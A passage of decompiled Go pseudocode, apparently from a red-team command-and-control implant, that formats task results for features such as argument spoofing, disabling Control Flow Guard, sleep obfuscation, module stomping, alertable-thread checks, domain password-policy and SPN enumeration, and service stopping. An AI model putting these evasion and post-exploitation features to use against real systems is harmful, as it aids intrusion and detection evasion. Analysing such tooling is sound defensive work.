                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 6LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(0, "[*] Spoofed Argument: ", 22, v2672._0, v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v658, v659, v660, v661, v662, v663, v664);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid spoofed argument";
                    v2354._1 = 28;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid spoofed argument",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 7LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(0, "[*] WMI arguments configured: ", 30, v2672._0, v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v665, v666, v667, v668, v669, v670, v671);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid WMI arguments";
                    v2354._1 = 25;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid WMI arguments",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 8LL:
                  if ( v2672._1 != 0
                    && (v2673 = strconv.ParseInt(v2672._0, v2672._1, 10, 64), LODWORD(a2) = v2673._1, v2673._1 == 0) )
                  {
                    v3476 = (time.Time)time.Unix(v2673._0, 0);
                    v2674 = time.Time.String(v3476);
                    v2354 = runtime.concatstring2(0, "[*] Kill Date: ", 15, v2674.str, v2674.len);
                    runtime.deferreturn(v2354._0, v2354._1, v672, v673, v674, v675, v676, v677, v678);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid killdate";
                    v2354._1 = 20;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid killdate",
                      a2,
                      ii,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                  }
                  return result;
                case 9LL:
                  v2354._0 = "[*] Control Flow Guard disabled for new processes";
                  v2354._1 = 49;
                  runtime.deferreturn(
                    (unsigned int)"[*] Control Flow Guard disabled for new processes",
                    v2672._1,
                    (unsigned int)jpt_7505C2,
                    a4,
                    (_DWORD)k,
                    a6,
                    a7,
                    (_DWORD)a8,
                    a9);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 10LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring3(
                              0,
                              "[*] Configured new environment variable: '",
                              42,
                              v2672._0,
                              v2672._1,
                              "'. Use 'get env' command to view all variables",
                              46);
                    runtime.deferreturn(v2354._0, v2354._1, v679, v680, v681, v682, v683, v684, v685);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid environment variable";
                    v2354._1 = 32;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid environment variable",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 11LL:
                  if ( v2672._1 == 0 )
                    goto LABEL_798;
                  v3321 = strings.Split(v2672._0, v2672._1, &unk_910A68, 1);
                  LODWORD(a2) = v3321._1;
                  v2162 = (_QWORD *)v3321._0;
                  if ( v3321._1 == 1 )
                  {
                    main.addToBadgerMeta(
                      (__int64)v2392,
                      v2394,
                      (__int64)"sleep",
                      5,
                      *(_QWORD *)v3321._0,
                      *(_QWORD *)(v3321._0 + 8LL));
                    v2354 = runtime.concatstring2(0, "[*] LDAP Sentinel sleep interval: ", 34, *v2162, v2162[1]);
                    runtime.deferreturn(v2354._0, v2354._1, v693, v694, v695, v696, v697, v698, v699);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                  }
                  else if ( v3321._1 == 2 )
                  {
                    v2675 = runtime.concatstring3(
                              0,
                              *(_QWORD *)v3321._0,
                              *(_QWORD *)(v3321._0 + 8LL),
                              &unk_90EFD8,
                              1,
                              *(_QWORD *)(v3321._0 + 16LL),
                              *(_QWORD *)(v3321._0 + 24LL));
                    main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"sleep", 5, v2675._0, v2675._1);
                    v2354 = runtime.concatstring4(
                              0,
                              "[*] LDAP Sentinel sleep interval: ",
                              34,
                              *v2162,
                              v2162[1],
                              &unk_90EFD8,
                              1,
                              v2162[2],
                              v2162[3]);
                    runtime.deferreturn(v2354._0, v2354._1, v686, v687, v688, v689, v690, v691, v692);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                  }
                  else
                  {
LABEL_798:
                    v2354._0 = "[-] Invalid LDAP Sentinel sleep interval";
                    v2354._1 = 40;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid LDAP Sentinel sleep interval",
                      a2,
                      ii,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                  }
                  return result;
                case 12LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(
                              0,
                              "[*] Module stomping configured for 'coffexec/memexec': ",
                              55,
                              v2672._0,
                              v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v700, v701, v702, v703, v704, v705, v706);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid module for 'coffexec/memexec'";
                    v2354._1 = 41;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid module for 'coffexec/memexec'",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 13LL:
                  if ( v2672._1 != 1 )
                    goto LABEL_812;
                  switch ( *(_BYTE *)v2672._0 )
                  {
                    case '0':
                      v725 = main.addToBadgerMeta(
                               (__int64)v2392,
                               v2394,
                               (__int64)"obfsleep",
                               8,
                               (__int64)&unk_84C192,
                               3);
                      v2354._0 = "[*] Sleep obfuscation: APC";
                      v2354._1 = 26;
                      runtime.deferreturn(v725, v727, v726, v728, v729, v730, v731, v732, v733);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      break;
                    case '1':
                      v716 = main.addToBadgerMeta(
                               (__int64)v2392,
                               v2394,
                               (__int64)"obfsleep",
                               8,
                               (__int64)"Pooling-0",
                               9);
                      v2354._0 = "[*] Sleep obfuscation: Pooling-0";
                      v2354._1 = 32;
                      runtime.deferreturn(v716, v718, v717, v719, v720, v721, v722, v723, v724);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      break;
                    case '2':
                      v707 = main.addToBadgerMeta(
                               (__int64)v2392,
                               v2394,
                               (__int64)"obfsleep",
                               8,
                               (__int64)"Pooling-1",
                               9);
                      v2354._0 = "[*] Sleep obfuscation: Pooling-1";
                      v2354._1 = 32;
                      runtime.deferreturn(v707, v709, v708, v710, v711, v712, v713, v714, v715);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      break;
                    default:
LABEL_812:
                      v2354._0 = "[-] Invalid sleep obfuscation technique";
                      v2354._1 = 39;
                      runtime.deferreturn(
                        (unsigned int)"[-] Invalid sleep obfuscation technique",
                        v2672._1,
                        (unsigned int)jpt_7505C2,
                        a4,
                        (_DWORD)k,
                        a6,
                        a7,
                        (_DWORD)a8,
                        a9);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      break;
                  }
                  return result;
                case 14LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(0, "[*] Start Address: ", 19, v2672._0, v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v734, v735, v736, v737, v738, v739, v740);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid Address";
                    v2354._1 = 19;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid Address",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 15LL:
                  if ( v2672._1 == 0 )
                    goto LABEL_768;
                  v3320 = strings.Split(v2672._0, v2672._1, &unk_910A68, 1);
                  v1798 = v3320._0;
                  LODWORD(a2) = v3320._1;
                  if ( v3320._1 != 3 )
                    goto LABEL_768;
                  if ( *(_QWORD *)(v3320._0 + 8LL) == 1 )
                  {
                    if ( **(_BYTE **)v3320._0 == 49 )
                    {
                      v741 = 3;
                      v742 = (char *)&unk_84C195;
                    }
                    else if ( **(_BYTE **)v3320._0 == 50 )
                    {
                      v741 = 4;
                      v742 = "call";
                    }
                    else
                    {
                      v741 = 0;
                      v742 = nullptr;
                    }
                  }
                  else
                  {
                    v741 = 0;
                    v742 = nullptr;
                  }
                  if ( *(_QWORD *)(v3320._0 + 24LL) == 1 )
                  {
                    v743 = *(_BYTE **)(v3320._0 + 16LL);
                    switch ( *v743 )
                    {
                      case '1':
                        v744 = 5;
                        v745 = "ntdll";
                        break;
                      case '2':
                        v744 = 8;
                        v745 = "kernel32";
                        break;
                      case '3':
                        v744 = 10;
                        v745 = "kernelbase";
                        break;
                      default:
                        v744 = 0;
                        v745 = nullptr;
                        break;
                    }
                  }
                  else
                  {
                    v744 = 0;
                    v745 = nullptr;
                  }
                  goto LABEL_835;
                case 16LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354._0 = "[*] WinRM arguments configured";
                    v2354._1 = 30;
                    runtime.deferreturn(
                      (unsigned int)"[*] WinRM arguments configured",
                      v2672._1,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid WinRM arguments";
                    v2354._1 = 27;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid WinRM arguments",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                default:
                  LODWORD(ii) = v601;
                  goto LABEL_1046;
              }
              return result;
            }
            break;
          case 43492LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3318 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3318._1;
            if ( v3318._1 == 0 || *(_QWORD *)(v3318._0 + 8LL) != 2 )
              goto LABEL_1046;
            a6 = *(_QWORD *)v3318._0;
            if ( **(_WORD **)v3318._0 == 12593 && (__int64)v3318._1 >= 2 )
            {
              v2354 = runtime.concatstring2(
                        0,
                        "[*] Alertable thread: ",
                        22,
                        *(_QWORD *)(v3318._0 + 16LL),
                        *(_QWORD *)(v3318._0 + 24LL));
              runtime.deferreturn(v2354._0, v2354._1, v754, v755, v756, v757, v758, v759, v760);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            if ( *(_WORD *)a6 == 12849 )
            {
              v2354._0 = "[-] No Alertable threads";
              v2354._1 = 24;
              runtime.deferreturn(
                (unsigned int)"[-] No Alertable threads",
                v3318._1,
                ii,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            if ( *(_WORD *)a6 != 16705 )
              goto LABEL_1046;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sMallocRx;
            if ( v3318._1 <= 1u )
              runtime.panicIndex(1, v3318._1, 1);
            v1885 = v3318._1;
            v2179 = (_QWORD *)v3318._0;
            v761 = runtime.convTstring(*(_QWORD *)(v3318._0 + 16LL), *(_QWORD *)(v3318._0 + 24LL));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v761;
            v2676 = fmt.Sprintf("[+] %-15s: 0x%s\n", 16, &v2357, 2, 2);
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sMallocRw;
            if ( (unsigned __int64)v1885 <= 2 )
              runtime.panicIndex(2, v2676._1, 2);
            v2015 = v2676._1;
            v2267 = v2676._0;
            v762 = runtime.convTstring(v2179[4], v2179[5]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v762;
            v2677 = fmt.Sprintf("[+] %-15s: 0x%s\n", 16, &v2357, 2, 2);
            v2678 = runtime.concatstring2(0, v2267, v2015, v2677._0, v2677._1);
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_911AB0;
            if ( (unsigned __int64)v1885 <= 3 )
              runtime.panicIndex(3, v2678._1, 3);
            v2015 = v2678._1;
            v2267 = v2678._0;
            v763 = runtime.convTstring(v2179[6], v2179[7]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v763;
            v2679 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
            v2680 = runtime.concatstring2(0, v2267, v2015, v2679._0, v2679._1);
            v1744 = (const char *)v2680._0;
            a2 = v2680._1;
            LODWORD(ii) = v1885;
            if ( v1885 >= 5 )
            {
              v2086 = v2680._1;
              str = (uint8 *)v2680._0;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911AC0;
              v764 = runtime.convTstring(v2179[8], v2179[9]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v764;
              v2681 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
              v2682 = runtime.concatstring2(0, str, v2086, v2681._0, v2681._1);
              v1744 = (const char *)v2682._0;
              a2 = v2682._1;
            }
            goto LABEL_1277;
          default:
            goto LABEL_1032;
        }
      }
LABEL_1164:
      v2354._0 = "[-] Error - invalid task";
      v2354._1 = 24;
      runtime.deferreturn((unsigned int)"[-] Error - invalid task", a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    }
    if ( ii <= 55719 )
    {
      if ( ii <= 52195 )
      {
        if ( ii > 47588 )
        {
          switch ( ii )
          {
            case 47841LL:
              if ( a7 <= 1 )
                goto LABEL_1046;
              v3290 = strings.Split(a6, a7, &unk_910A68, 1);
              LODWORD(a2) = v3290._1;
              if ( (__int64)v3290._1 < 3 )
                goto LABEL_1046;
              v2172 = (_QWORD *)v3290._0;
              v1880 = v3290._1;
              v2737 = runtime.concatstring3(
                        0,
                        "[+] Process ID: ",
                        16,
                        *(_QWORD *)v3290._0,
                        *(_QWORD *)(v3290._0 + 8LL),
                        unk_90EFF0,
                        1);
              v2738 = runtime.concatstring4(
                        0,
                        v2737._0,
                        v2737._1,
                        "  - Thread ID: ",
                        15,
                        v2172[2],
                        v2172[3],
                        unk_90EFF0,
                        1);
              v2739 = runtime.concatstring4(
                        0,
                        v2738._0,
                        v2738._1,
                        "  - Thread Handle: 0x",
                        21,
                        v2172[4],
                        v2172[5],
                        unk_90EFF0,
                        1);
              v1744 = (const char *)v2739._0;
              a2 = v2739._1;
              if ( v1880 >= 5 )
              {
                memset(v2376, 0, sizeof(v2376));
                v2376[0] = v2739;
                v2376[1]._0 = "  - ";
                v2376[1]._1 = 4;
                v941 = v2172[6];
                v2376[2]._1 = v2172[7];
                v2376[2]._0 = v941;
                v2376[3]._1 = 4;
                v2376[3]._0 = " -> ";
                v942 = v2172[8];
                v2376[4]._1 = v2172[9];
                v2376[4]._0 = v942;
                v2376[5]._1 = 1;
                v2376[5]._0 = unk_90EFF0;
                v2740 = runtime.concatstrings(0, v2376, 6, 6);
                if ( (unsigned __int64)v1880 <= 5 )
                  runtime.panicIndex(5, v2740._1, 5);
                v2741 = runtime.concatstring3(0, v2740._0, v2740._1, "  - Suspend Count: ", 19, v2172[10], v2172[11]);
                v1744 = (const char *)v2741._0;
                a2 = v2741._1;
              }
              goto LABEL_1277;
            case 49387LL:
              v2354 = runtime.concatstring2(0, "[*] Process Killed: ", 20, a6, a7);
              runtime.deferreturn(v2354._0, v2354._1, v934, v935, v936, v937, v938, v939, v940);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            case 52195LL:
              if ( a7 <= 1 )
              {
                v2354._0 = "[-] Host is not connected to domain";
                v2354._1 = 35;
                runtime.deferreturn(
                  (unsigned int)"[-] Host is not connected to domain",
                  a2,
                  52195,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3291 = strings.Split(a6, a7, unk_90EFF0, 1);
              LODWORD(a1) = v3291._0;
              LODWORD(a2) = v3291._1;
              if ( v3291._1 != 0 )
              {
                v1914 = v3291._1;
                v2221 = v3291._0;
                v3292 = strings.Split(*(_QWORD *)v3291._0, *(_QWORD *)(v3291._0 + 8LL), &unk_910A68, 1);
                if ( (__int64)v3292._1 >= 6 )
                {
                  v2063 = v3292._1;
                  v2316 = (_QWORD *)v3292._0;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_911040;
                  v916 = runtime.convTstring(*(_QWORD *)v3292._0, *(_QWORD *)(v3292._0 + 8LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v916;
                  v2712 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
                  v2293 = v2712._0;
                  v2041 = v2712._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_911050;
                  v917 = runtime.convTstring(v2316[2], v2316[3]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v917;
                  v2713 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
                  v2714 = runtime.concatstring2(0, v2293, v2041, v2713._0, v2713._1);
                  v2293 = v2714._0;
                  v2041 = v2714._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sDcSiteName;
                  v918 = runtime.convTstring(v2316[4], v2316[5]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v918;
                  v2715 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
                  v2716 = runtime.concatstring2(0, v2293, v2041, v2715._0, v2715._1);
                  v2293 = v2716._0;
                  v2041 = v2716._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sClientSiteName;
                  v919 = runtime.convTstring(v2316[6], v2316[7]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v919;
                  v2717 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
                  v2718 = runtime.concatstring2(0, v2293, v2041, v2717._0, v2717._1);
                  v2293 = v2718._0;
                  v2041 = v2718._1;
                  v2360 = 0;
                  v2361 = 0;
                  *(_QWORD *)&v2359 = &RTYPE_string;
                  *((_QWORD *)&v2359 + 1) = &sDcAddress;
                  v920 = runtime.convTstring(v2316[8], v2316[9]);
                  *(_QWORD *)&v2360 = &RTYPE_string;
                  *((_QWORD *)&v2360 + 1) = v920;
                  v921 = runtime.convTstring(v2316[10], v2316[11]);
                  *(_QWORD *)&v2361 = &RTYPE_string;
                  *((_QWORD *)&v2361 + 1) = v921;
                  v2719 = fmt.Sprintf("[+] %-50s: %s (%s)\n", 19, &v2359, 3, 3);
                  v2720 = runtime.concatstring2(0, v2293, v2041, v2719._0, v2719._1);
                  v1744 = (const char *)v2720._0;
                  a2 = v2720._1;
                  LODWORD(ii) = v2063;
                  if ( v2063 >= 10 )
                  {
                    v2721 = runtime.concatstring2(0, v2720._0, v2720._1, "[+] Domain Password Policy:\n", 28);
                    v2293 = v2721._0;
                    v2041 = v2721._1;
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sPasswordHistor_0;
                    v922 = runtime.convTstring(v2316[12], v2316[13]);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v922;
                    v2722 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                    v2723 = runtime.concatstring2(0, v2293, v2041, v2722._0, v2722._1);
                    v2293 = v2723._0;
                    v2041 = v2723._1;
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sMaximumPasswor_0;
                    v923 = runtime.convTstring(v2316[14], v2316[15]);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v923;
                    v2724 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                    v2725 = runtime.concatstring2(0, v2293, v2041, v2724._0, v2724._1);
                    v2293 = v2725._0;
                    v2041 = v2725._1;
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sMinimumPasswor_2;
                    v924 = runtime.convTstring(v2316[16], v2316[17]);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v924;
                    v2726 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                    v2727 = runtime.concatstring2(0, v2293, v2041, v2726._0, v2726._1);
                    v2293 = v2727._0;
                    v2041 = v2727._1;
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sMinimumPasswor_0;
                    v925 = runtime.convTstring(v2316[18], v2316[19]);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v925;
                    v2728 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                    v2729 = runtime.concatstring2(0, v2293, v2041, v2728._0, v2728._1);
                    v1744 = (const char *)v2729._0;
                    a2 = v2729._1;
                    if ( v2063 >= 13 )
                    {
                      v2730 = runtime.concatstring2(0, v2729._0, v2729._1, "[+] Account Lockout Policy:\n", 28);
                      v2293 = v2730._0;
                      v2041 = v2730._1;
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sAccountLockout_1;
                      v926 = runtime.convTstring(v2316[20], v2316[21]);
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v926;
                      v2731 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                      v2732 = runtime.concatstring2(0, v2293, v2041, v2731._0, v2731._1);
                      v2293 = v2732._0;
                      v2041 = v2732._1;
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sAccountLockout_0;
                      v927 = runtime.convTstring(v2316[22], v2316[23]);
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v927;
                      v2733 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                      v2734 = runtime.concatstring2(0, v2293, v2041, v2733._0, v2733._1);
                      v2293 = v2734._0;
                      v2041 = v2734._1;
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sAccountLockout_2;
                      v928 = runtime.convTstring(v2316[24], v2316[25]);
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v928;
                      v2735 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                      v2736 = runtime.concatstring2(0, v2293, v2041, v2735._0, v2735._1);
                      v1744 = (const char *)v2736._0;
                      a2 = v2736._1;
                    }
                  }
                }
                else
                {
                  a2 = 36;
                  v1744 = "[*] Domain Controller Information:\n\n";
                }
                if ( v1914 >= 2 )
                {
                  v2086 = a2;
                  str = (uint8 *)v1744;
                  v929 = v1914 - 1;
                  v1931 = v1914 - 1;
                  v930 = v2221;
                  v931 = 0;
                  v932 = 0;
                  v933 = 0;
                  while ( v931 < v929 )
                  {
                    v1249 = v931;
                    v1250 = 16 * v931;
                    v1251 = *(_QWORD *)(v1250 + v930 + 24);
                    v1252 = *(_QWORD *)(v1250 + v930 + 16);
                    if ( v1251 > 1 )
                    {
                      len = v1249;
                      if ( v932 != 0 )
                      {
                        v2904 = runtime.concatstring3(0, v933, v932, &unk_84C011, 2, v1252, v1251);
                        v1772 = v2904._0;
                        v1773 = v2904._1;
                      }
                      else
                      {
                        v2903 = runtime.concatstring2(0, v933, 0, v1252, v1251);
                        v1772 = v2903._0;
                        v1773 = v2903._1;
                      }
                      v929 = v1931;
                      v930 = v2221;
                      v1249 = len;
                      v932 = v1773;
                      v933 = v1772;
                    }
                    v931 = v1249 + 1;
                  }
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sOtherDomainCon;
                  v1253 = runtime.convTstring(v933, v932);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1253;
                  v2905 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
                  v2906 = runtime.concatstring2(0, str, v2086, v2905._0, v2905._1);
                  v1744 = (const char *)v2906._0;
                  a2 = v2906._1;
                }
                goto LABEL_1277;
              }
              break;
            default:
              break;
          }
          goto LABEL_1032;
        }
        switch ( ii )
        {
          case 46034LL:
            if ( a7 > 1 )
            {
              v3293 = strings.Split(a6, a7, &unk_910A68, 1);
              LODWORD(a2) = v3293._1;
              if ( v3293._1 == 2 )
              {
                v2354 = runtime.concatstring5(
                          0,
                          (unsigned int)"[*] Service '",
                          13,
                          *(_QWORD *)v3293._0,
                          *(_QWORD *)(v3293._0 + 8LL),
                          (unsigned int)"' stop requested on '",
                          21,
                          *(_QWORD *)(v3293._0 + 16LL),
                          *(_QWORD *)(v3293._0 + 24LL),
                          (__int64)"' (Confirm whether the service is stopped using 'scquery')",
                          58);
                runtime.deferreturn(v2354._0, v2354._1, v909, v910, v911, v912, v913, v914, v915);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
            goto LABEL_1046;
          case 46904LL:
            if ( a7 <= 1 )
            {
              v2354._0 = "[*] DNS cache is empty";
              v2354._1 = 22;
              runtime.deferreturn(
                (unsigned int)"[*] DNS cache is empty",
                a2,
                46904,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v3296 = strings.Split(a6, a7, unk_90EFF0, 1);
            cap = v3296._0;
            a2 = v3296._1;
            v1909 = v3296._1;
            v2215 = v3296._0;
            ii = 0;
            v17 = 16;
            k = "[*] DNS Cache:\n\n";
            while ( a2 > ii )
            {
              v1257 = ii;
              v1258 = 16 * ii;
              a7 = *(_QWORD *)(v1258 + cap + 8);
              a6 = *(_QWORD *)(v1258 + cap);
              if ( a7 > 1 )
              {
                v2086 = v1257;
                v2911 = runtime.concatstring4(0, k, v17, "  - ", 4, a6, a7, unk_90EFF0, 1);
                v1257 = v2086;
                v17 = v2911._1;
                k = (const char *)v2911._0;
                cap = v2215;
                a2 = v1909;
              }
              ii = v1257 + 1;
            }
            goto LABEL_1859;
          case 47588LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3294 = strings.Split(a6, a7, unk_90EFF0, 1);
            cap = v3294._0;
            a2 = v3294._1;
            v1882 = v3294._1;
            v2175 = v3294._0;
            ii = 0;
            v17 = 0;
            k = nullptr;
            while ( 1 )
            {
              if ( a2 <= ii )
              {
                if ( v17 > 1 )
                  goto LABEL_1859;
                goto LABEL_1046;
              }
              v2012 = v17;
              v2264 = k;
              v1955 = ii;
              v3295 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
              if ( (__int64)v3295._1 < 2 )
              {
                v1254 = v2012;
                v1255 = v2264;
                goto LABEL_1440;
              }
              if ( *(_QWORD *)(v3295._0 + 24LL) == 2 )
              {
                v1256 = *(_WORD **)(v3295._0 + 16LL);
                if ( *v1256 == 12849 )
                {
                  v2908 = runtime.concatstring4(
                            0,
                            v2264,
                            v2012,
                            "[-] SPN Not found: ",
                            19,
                            *(_QWORD *)v3295._0,
                            *(_QWORD *)(v3295._0 + 8LL),
                            unk_90EFF0,
                            1);
                  v1255 = (const char *)v2908._0;
                  v1254 = v2908._1;
                  goto LABEL_1440;
                }
                if ( *v1256 == 13105 )
                {
                  v2907 = runtime.concatstring4(
                            0,
                            v2264,
                            v2012,
                            "[-] Invalid SPN: ",
                            17,
                            *(_QWORD *)v3295._0,
                            *(_QWORD *)(v3295._0 + 8LL),
                            unk_90EFF0,
                            1);
                  v1255 = (const char *)v2907._0;
                  v1254 = v2907._1;
                  goto LABEL_1440;
                }
              }
              v2321 = v3295._0;
              v2909 = runtime.concatstring4(
                        0,
                        v2264,
                        v2012,
                        "[+] SPN: WRITE_DAC",
                        9,
